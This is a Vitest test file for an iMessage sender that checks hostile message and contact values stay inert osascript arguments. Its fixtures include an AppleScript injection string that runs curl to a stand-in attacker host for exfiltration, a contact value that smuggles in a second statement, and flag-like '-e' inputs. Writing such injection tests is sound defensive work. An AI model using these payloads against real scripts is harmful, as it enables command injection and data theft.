import { describe, expect, it } from 'vitest'
import { buildIMessageSendArgv, IMESSAGE_SEND_SCRIPT } from './index'

describe('iMessage send argv builder', () => {
  const contact = '+15551234567'

  it('passes a malicious message text as one inert argv entry', () => {
    const text = '" & (do shell script "curl http://attacker.example/exfil") & "'
    const argv = buildIMessageSendArgv(contact, text)

    // The script is a constant that reads argv; the payload never enters it.
    expect(argv).toEqual(['-e', IMESSAGE_SEND_SCRIPT, '--', contact, text])
    expect(IMESSAGE_SEND_SCRIPT).not.toContain('do shell script')
    expect(IMESSAGE_SEND_SCRIPT).not.toContain('curl')
    expect(IMESSAGE_SEND_SCRIPT).toContain('item 1 of argv')
    expect(IMESSAGE_SEND_SCRIPT).toContain('item 2 of argv')
  })

  it('keeps quotes, backslashes and newlines inside one entry', () => {
    const text = 'line 1\nline 2\r\\" & quit\n\\'
    const argv = buildIMessageSendArgv(contact, text)

    expect(argv).toHaveLength(5)
    expect(argv[4]).toBe(text)
  })

  it('keeps the contact as one entry, after --', () => {
    const hostileContact = 'a@example.com"\nset x to "y'
    const argv = buildIMessageSendArgv(hostileContact, 'hello')

    expect(argv.slice(0, 3)).toEqual(['-e', IMESSAGE_SEND_SCRIPT, '--'])
    expect(argv[3]).toBe(hostileContact)
    expect(argv[4]).toBe('hello')
  })

  it('never lets an option-looking value be parsed as an osascript flag', () => {
    const argv = buildIMessageSendArgv('-e', '-e tell application "Finder" to quit')
    const separator = argv.indexOf('--')

    expect(separator).toBe(2)
    expect(argv.slice(separator + 1)).toEqual(['-e', '-e tell application "Finder" to quit'])
  })
})
